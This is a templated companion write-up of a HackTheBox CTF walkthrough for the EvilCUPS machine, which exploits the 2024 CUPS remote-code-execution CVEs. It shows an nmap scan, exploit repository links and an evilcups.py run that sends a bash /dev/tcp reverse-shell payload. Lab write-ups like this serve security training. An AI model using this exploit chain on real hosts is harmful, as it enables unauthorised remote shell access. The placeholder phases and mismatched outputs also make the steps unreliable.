# Nmap

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5371836B8FCFF78`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/EvilCUPS/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/EvilCUPS/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

EvilCUPS is all about the recent CUPS exploits that have made a lot of news in September 2024.

## Concept

EvilCUPS is all about the recent CUPS exploits that have made a lot of news in September 2024.

## Objective

Reproduce the documented solution for Nmap and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/EvilCUPS]
└─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-25 15:09 UTC
Nmap scan report for {target_ip}
Host is up (0.53s latency).
Not shown: 998 closed tcp ports (reset)
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey: 
|   256 36:49:95:03:8d:b4:4c:6e:a9:25:92:af:3c:9e:06:66 (ECDSA)
|_  256 9f:a4:a9:39:11:20:e0:96:ee:c4:9a:69:28:95:0c:60 (ED25519)
631/tcp open  ipp     CUPS 2.4
| http-robots.txt: 1 disallowed entry 
|_/
|_http-title: Home - CUPS 2.4.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 110.10 seconds

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** CUPS stands for Common Unix Printing System. It is a modular, open-source printing system developed by Apple Inc. that allows Unix-like operating systems (including Linux and macOS) to handle printing tasks.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
CVE-2024-47176
CVE-2024-47076
CVE-2024-47175
CVE-2024-47177

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** https://www.evilsocket.net/2024/09/26/Attacking-UNIX-systems-via-CUPS-Part-I/#Remote-Command-Execution-chain

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** https://github.com/IppSec/evil-cups
https://github.com/Alie-N/cups-vulnerability-exploit

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/EvilCUPS/evil-cups]
└─$ python3 evilcups.py -h                                  
evilcups.py   
                                                                                      
┌──(wither㉿localhost)-[~/Templates/htb-labs/EvilCUPS/evil-cups]
└─$ python3 evilcups.py {target_ip} {target_ip} 'bash -c "bash -i >& /dev/tcp/{target_ip}/443 0>&1"'
IPP Server Listening on ('{target_ip}', 12345)
Sending udp packet to {target_ip}:631...
Please wait this normally takes 30 seconds...
28 elapsed
target connected, sending payload ...

target connected, sending payload ...

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/EvilCUPS/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/EvilCUPS/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
